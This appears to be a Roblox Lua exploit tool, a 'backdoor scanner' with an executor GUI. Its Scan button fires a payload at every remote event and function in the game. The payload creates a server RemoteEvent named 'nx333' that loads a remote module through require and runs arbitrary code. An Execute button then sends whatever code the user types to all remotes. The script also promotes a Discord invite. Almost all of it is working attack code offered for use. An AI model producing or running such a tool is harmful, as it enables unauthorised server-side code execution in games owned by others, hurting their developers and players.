--[=[
 d888b  db    db d888888b      .d888b.      db      db    db  .d8b.  
88' Y8b 88    88   `88'        VP  `8D      88      88    88 d8' `8b 
88      88    88    88            odD'      88      88    88 88ooo88 
88  ooo 88    88    88          .88'        88      88    88 88~~~88 
88. ~8~ 88b  d88   .88.        j88.         88booo. 88b  d88 88   88    @uniquadev
 Y888P  ~Y8888P' Y888888P      888888D      Y88888P ~Y8888P' YP   YP  CONVERTER 
]=]

-- Instances: 26 | Scripts: 5 | Modules: 0 | Tags: 0
local G2L = {};

-- StarterGui.NXGUI
G2L["1"] = Instance.new("ScreenGui", game:GetService("Players").LocalPlayer:WaitForChild("PlayerGui"));
G2L["1"]["Name"] = [[NXGUI]];
G2L["1"]["ZIndexBehavior"] = Enum.ZIndexBehavior.Sibling;
G2L["1"]["ResetOnSpawn"] = false;


-- StarterGui.NXGUI.Frame
G2L["2"] = Instance.new("Frame", G2L["1"]);
G2L["2"]["Active"] = true;
G2L["2"]["BackgroundColor3"] = Color3.fromRGB(0, 0, 0);
G2L["2"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["2"]["BorderSizePixel"] = 0;
G2L["2"]["Position"] = UDim2.new(0, 80, 0, 14);
G2L["2"]["Size"] = UDim2.new(0, 491, 0, 287);
G2L["2"]["Draggable"] = true;


-- StarterGui.NXGUI.Frame.UICorner
G2L["3"] = Instance.new("UICorner", G2L["2"]);



-- StarterGui.NXGUI.Frame.TextLabel
G2L["4"] = Instance.new("TextLabel", G2L["2"]);
G2L["4"]["BackgroundColor3"] = Color3.fromRGB(0, 0, 0);
G2L["4"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["4"]["BorderSizePixel"] = 0;
G2L["4"]["FontFace"] = Font.new([[rbxasset://fonts/families/FredokaOne.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["4"]["Position"] = UDim2.new(0, 147, 0, 241);
G2L["4"]["Size"] = UDim2.new(0, 113, 0, 46);
G2L["4"]["Text"] = [[n_3nq]];
G2L["4"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["4"]["TextSize"] = 38;


-- StarterGui.NXGUI.Frame.TextLabel.TextLabel
G2L["5"] = Instance.new("TextLabel", G2L["4"]);
G2L["5"]["BackgroundColor3"] = Color3.fromRGB(0, 0, 0);
G2L["5"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["5"]["BorderSizePixel"] = 0;
G2L["5"]["FontFace"] = Font.new([[rbxasset://fonts/families/FredokaOne.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["5"]["Position"] = UDim2.new(0, 121, 0, 0);
G2L["5"]["Size"] = UDim2.new(0, 67, 0, 46);
G2L["5"]["Text"] = [[exe]];
G2L["5"]["TextColor3"] = Color3.fromRGB(0, 170, 255);
G2L["5"]["TextSize"] = 38;


-- StarterGui.NXGUI.Frame.SCAN
G2L["6"] = Instance.new("TextButton", G2L["2"]);
G2L["6"]["BackgroundColor3"] = Color3.fromRGB(0, 170, 255);
G2L["6"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["6"]["BorderSizePixel"] = 0;
G2L["6"]["FontFace"] = Font.new([[rbxasset://fonts/families/FredokaOne.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["6"]["Name"] = [[SCAN]];
G2L["6"]["Position"] = UDim2.new(0, 116, 0, 106);
G2L["6"]["Size"] = UDim2.new(0, 260, 0, 76);
G2L["6"]["Text"] = [[Scan game]];
G2L["6"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["6"]["TextSize"] = 32;


-- StarterGui.NXGUI.Frame.SCAN.UICorner
G2L["7"] = Instance.new("UICorner", G2L["6"]);



-- StarterGui.NXGUI.Frame.SCAN.LocalScript
G2L["8"] = Instance.new("LocalScript", G2L["6"]);



-- StarterGui.NXGUI.Frame.BAR
G2L["9"] = Instance.new("Frame", G2L["2"]);
G2L["9"]["BackgroundColor3"] = Color3.fromRGB(0, 0, 0);
G2L["9"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["9"]["BorderSizePixel"] = 0;
G2L["9"]["Name"] = [[BAR]];
G2L["9"]["Position"] = UDim2.new(0, 75, 0, 11);
G2L["9"]["Size"] = UDim2.new(0, 342, 0, 49);


-- StarterGui.NXGUI.Frame.BAR.UICorner
G2L["a"] = Instance.new("UICorner", G2L["9"]);



-- StarterGui.NXGUI.Frame.BAR.UIStroke
G2L["b"] = Instance.new("UIStroke", G2L["9"]);
G2L["b"]["Color"] = Color3.fromRGB(255, 255, 255);


-- StarterGui.NXGUI.Frame.BAR.TextButton
G2L["c"] = Instance.new("TextButton", G2L["9"]);
G2L["c"]["BackgroundColor3"] = Color3.fromRGB(0, 170, 255);
G2L["c"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["c"]["BorderSizePixel"] = 0;
G2L["c"]["FontFace"] = Font.new([[rbxasset://fonts/families/FredokaOne.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["c"]["Position"] = UDim2.new(0, 11, 0, 5);
G2L["c"]["Size"] = UDim2.new(0, 127, 0, 38);
G2L["c"]["Text"] = [[Close]];
G2L["c"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["c"]["TextSize"] = 29;


-- StarterGui.NXGUI.Frame.BAR.TextButton.UICorner
G2L["d"] = Instance.new("UICorner", G2L["c"]);



-- StarterGui.NXGUI.Frame.BAR.TextButton.LocalScript
G2L["e"] = Instance.new("LocalScript", G2L["c"]);



-- StarterGui.NXGUI.Frame.BAR.TextButton
G2L["f"] = Instance.new("TextButton", G2L["9"]);
G2L["f"]["BackgroundColor3"] = Color3.fromRGB(0, 170, 255);
G2L["f"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["f"]["BorderSizePixel"] = 0;
G2L["f"]["FontFace"] = Font.new([[rbxasset://fonts/families/FredokaOne.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["f"]["Position"] = UDim2.new(0, 204, 0, 5);
G2L["f"]["Size"] = UDim2.new(0, 127, 0, 38);
G2L["f"]["Text"] = [[Discord server]];
G2L["f"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["f"]["TextSize"] = 20;


-- StarterGui.NXGUI.Frame.BAR.TextButton.UICorner
G2L["10"] = Instance.new("UICorner", G2L["f"]);



-- StarterGui.NXGUI.Frame.BAR.TextButton.LocalScript
G2L["11"] = Instance.new("LocalScript", G2L["f"]);



-- StarterGui.NXGUI.Frame.TextBox
G2L["12"] = Instance.new("TextBox", G2L["2"]);
G2L["12"]["BackgroundColor3"] = Color3.fromRGB(0, 0, 0);
G2L["12"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["12"]["BorderSizePixel"] = 0;
G2L["12"]["ClearTextOnFocus"] = false;
G2L["12"]["ClipsDescendants"] = true;
G2L["12"]["FontFace"] = Font.new([[rbxasset://fonts/families/Ubuntu.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["12"]["MultiLine"] = true;
G2L["12"]["Position"] = UDim2.new(0, 75, 0, 91);
G2L["12"]["Size"] = UDim2.new(0, 342, 0, 84);
G2L["12"]["Text"] = [[Backdoor found! Enter script here and click "Execute".]];
G2L["12"]["TextColor3"] = Color3.fromRGB(0, 170, 255);
G2L["12"]["TextSize"] = 12;
G2L["12"]["TextWrapped"] = true;
G2L["12"]["TextXAlignment"] = Enum.TextXAlignment.Left;
G2L["12"]["TextYAlignment"] = Enum.TextYAlignment.Top;
G2L["12"]["Visible"] = false;


-- StarterGui.NXGUI.Frame.TextBox.UICorner
G2L["13"] = Instance.new("UICorner", G2L["12"]);



-- StarterGui.NXGUI.Frame.TextBox.UIStroke
G2L["14"] = Instance.new("UIStroke", G2L["12"]);
G2L["14"]["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;
G2L["14"]["Color"] = Color3.fromRGB(255, 255, 255);


-- StarterGui.NXGUI.Frame.CLEARBU
G2L["15"] = Instance.new("TextButton", G2L["2"]);
G2L["15"]["BackgroundColor3"] = Color3.fromRGB(0, 170, 255);
G2L["15"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["15"]["BorderSizePixel"] = 0;
G2L["15"]["FontFace"] = Font.new([[rbxasset://fonts/families/FredokaOne.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["15"]["Name"] = [[CLEARBU]];
G2L["15"]["Position"] = UDim2.new(0, 258, 0, 197);
G2L["15"]["Size"] = UDim2.new(0, 159, 0, 44);
G2L["15"]["Text"] = [[Clear]];
G2L["15"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["15"]["TextSize"] = 32;
G2L["15"]["Visible"] = false;


-- StarterGui.NXGUI.Frame.CLEARBU.UICorner
G2L["16"] = Instance.new("UICorner", G2L["15"]);



-- StarterGui.NXGUI.Frame.CLEARBU.LocalScript
G2L["17"] = Instance.new("LocalScript", G2L["15"]);



-- StarterGui.NXGUI.Frame.EXEBUTTON
G2L["18"] = Instance.new("TextButton", G2L["2"]);
G2L["18"]["BackgroundColor3"] = Color3.fromRGB(0, 170, 255);
G2L["18"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["18"]["BorderSizePixel"] = 0;
G2L["18"]["FontFace"] = Font.new([[rbxasset://fonts/families/FredokaOne.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["18"]["Name"] = [[EXEBUTTON]];
G2L["18"]["Position"] = UDim2.new(0, 75, 0, 197);
G2L["18"]["Size"] = UDim2.new(0, 159, 0, 44);
G2L["18"]["Text"] = [[Execute]];
G2L["18"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["18"]["TextSize"] = 32;
G2L["18"]["Visible"] = false;


-- StarterGui.NXGUI.Frame.EXEBUTTON.UICorner
G2L["19"] = Instance.new("UICorner", G2L["18"]);



-- StarterGui.NXGUI.Frame.EXEBUTTON.LocalScript
G2L["1a"] = Instance.new("LocalScript", G2L["18"]);



-- StarterGui.NXGUI.Frame.SCAN.LocalScript
local function C_8()
local script = G2L["8"];
	local rqm = [[
	local nx333 =Instance.new("RemoteEvent")
	nx333.Parent = workspace
	nx333.Name = "nx333"
	nx333.OnServerEvent:Connect(function(_, code)
	    require(0x34A62CEB9):SpawnS(code, workspace)
	end)
	]]
	
	script.Parent.MouseButton1Click:Connect(function()
		    script.Parent.Parent.SCAN.Text = "Scanning..."
	
			    local Services = {}
	
			    for _, serviceName in ipairs({
					        "Players",
					        "Workspace",
					        "Lighting",
					        "ReplicatedStorage",
					        "ReplicatedFirst",
					        "ServerStorage",
					        "ServerScriptService",
					        "StarterGui",
					        "StarterPack",
					        "StarterPlayer",
					        "Teams",
					        "SoundService",
					        "TweenService",
					        "RunService",
					        "UserInputService",
					        "ContextActionService",
					        "HttpService",
					        "TeleportService",
					        "MarketplaceService",
					        "DataStoreService",
					        "CollectionService",
					        "PhysicsService",
					        "PathfindingService",
					        "TextService",
					        "Chat",
					        "LocalizationService",
					        "GuiService",
					        "ProximityPromptService",
					    }) do
					        Services[serviceName] = game:GetService(serviceName)
					    end
	
		    for _, service in pairs(Services) do
			        for _, remote in ipairs(service:GetDescendants()) do
	
				            if remote:IsA("RemoteEvent") then
					                pcall(function()
						                    remote:FireServer(rqm)
					end)
	
					            elseif remote:IsA("RemoteFunction") then
					                pcall(function()
						                    remote:InvokeServer(rqm)
					end)
	
					            elseif remote:IsA("UnreliableRemoteEvent") then
					                pcall(function()
						                    remote:FireServer(rqm)
					end)
				end
	
			end
		end
	
		    task.wait(3)
	
		    if workspace:FindFirstChild("nx333") then
			        script.Parent.Parent.CLEARBU.Visible = true
			        script.Parent.Parent.EXEBUTTON.Visible = true
			        script.Parent.Parent.TextBox.Visible = true
			        script.Parent.Parent.SCAN.Visible = false
		else
			        script.Parent.Parent.SCAN.Text = "No backdoor D:"
		end
	end) 
end;
task.spawn(C_8);
-- StarterGui.NXGUI.Frame.BAR.TextButton.LocalScript
local function C_e()
local script = G2L["e"];
	script.Parent.MouseButton1Up:Connect(function()
		script.Parent.Parent.Parent.Parent.Parent.NXGUI:Destroy()
	end)
end;
task.spawn(C_e);
-- StarterGui.NXGUI.Frame.BAR.TextButton.LocalScript
local function C_11()
local script = G2L["11"];
	script.Parent.MouseButton1Up:Connect(function()
		setclipboard("https://discord.gg/GbKtW5QjTm")
		local Hint = Instance.new("Hint",game.Workspace)
		Hint.Text = "Copied to clipboard!"
		task.wait(1.5)
		Hint:Destroy()
	end)
end;
task.spawn(C_11);
-- StarterGui.NXGUI.Frame.CLEARBU.LocalScript
local function C_17()
local script = G2L["17"];
	script.Parent.MouseButton1Up:Connect(function()
		script.Parent.Parent.TextBox.Text = ""
	end)
end;
task.spawn(C_17);
-- StarterGui.NXGUI.Frame.EXEBUTTON.LocalScript
local function C_1a()
local script = G2L["1a"];
	script.Parent.MouseButton1Up:Connect(function()
		    local textbox = script.Parent.Parent.TextBox
		    local text = textbox.Text
		    local Services = {}
	
		    for _, serviceName in ipairs({
			        "Players",
			        "Workspace",
			        "Lighting",
			        "ReplicatedStorage",
			        "ReplicatedFirst",
			        "ServerStorage",
			        "ServerScriptService",
			        "StarterGui",
			        "StarterPack",
			        "StarterPlayer",
			        "Teams",
			        "SoundService",
			        "TweenService",
			        "RunService",
			        "UserInputService",
			        "ContextActionService",
			        "HttpService",
			        "TeleportService",
			        "MarketplaceService",
			        "DataStoreService",
			        "CollectionService",
			        "PhysicsService",
			        "PathfindingService",
			        "TextService",
			        "Chat",
			        "LocalizationService",
			        "GuiService",
			        "ProximityPromptService",
			    }) do
			        Services[serviceName] = game:GetService(serviceName)
		end
	
		    for _, service in pairs(Services) do
			        for _, remote in ipairs(service:GetDescendants()) do
				            if remote:IsA("RemoteEvent") then
					pcall(function()
					remote:FireServer(text)
					end)
					elseif remote:IsA("RemoteFunction") then
					pcall(function()
					remote:InvokeServer(text)
				    end)
					elseif remote:IsA("UnreliableRemoteEvent") then
					pcall(function()
				    remote:FireServer(text)
					end)
				end
			end
		end
	end)
end;
task.spawn(C_1a);

return G2L["1"], require;
